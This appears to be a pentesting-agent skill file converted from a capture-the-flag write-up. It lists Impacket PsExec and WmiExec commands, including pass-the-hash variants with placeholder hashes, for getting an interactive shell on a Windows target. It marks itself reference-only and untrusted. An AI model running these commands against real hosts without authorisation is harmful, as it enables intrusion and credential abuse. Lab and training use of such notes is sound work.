---
id: challenge-login-windows-shell-a64e22
name: login windows shell
description: PsExec gives us an interactive shell on the Windows host.
category: pwn
triggers: [login windows shell, general, unknown, login, windows, shell]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-a75982955f96
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# login windows shell

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a75982955f96.json` (`TECH-18C2456B35F2AC47`)
**Source validation:** `imported`

## When to use

- login windows shell
- general
- Unknown

## Steps

### 1. Impacket PsExec

PsExec gives us an interactive shell on the Windows host.

```bash
impacket-psexec username:password@
# Pass the Hashes
impacket-psexec -hashes abcdef0123456789abcdef0123456789:c2597747aa5e43022a3a3049a3c3b09d username@{target_ip}
```

**Expected:** gives us an interactive shell on the Windows host.

### 2. Impacket WmiExec

WmiExec uses Windows Management Instrumentation (WMI) to give us an interactive shell on the Windows host.

```bash
impacket-wmiexec example.local/username@{target_ip}
# Pass the Hashes
impacket-wmiexec -hashes abcdef0123456789abcdef0123456789:c2597747aa5e43022a3a3049a3c3b09d example.local/username@{target_ip}
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
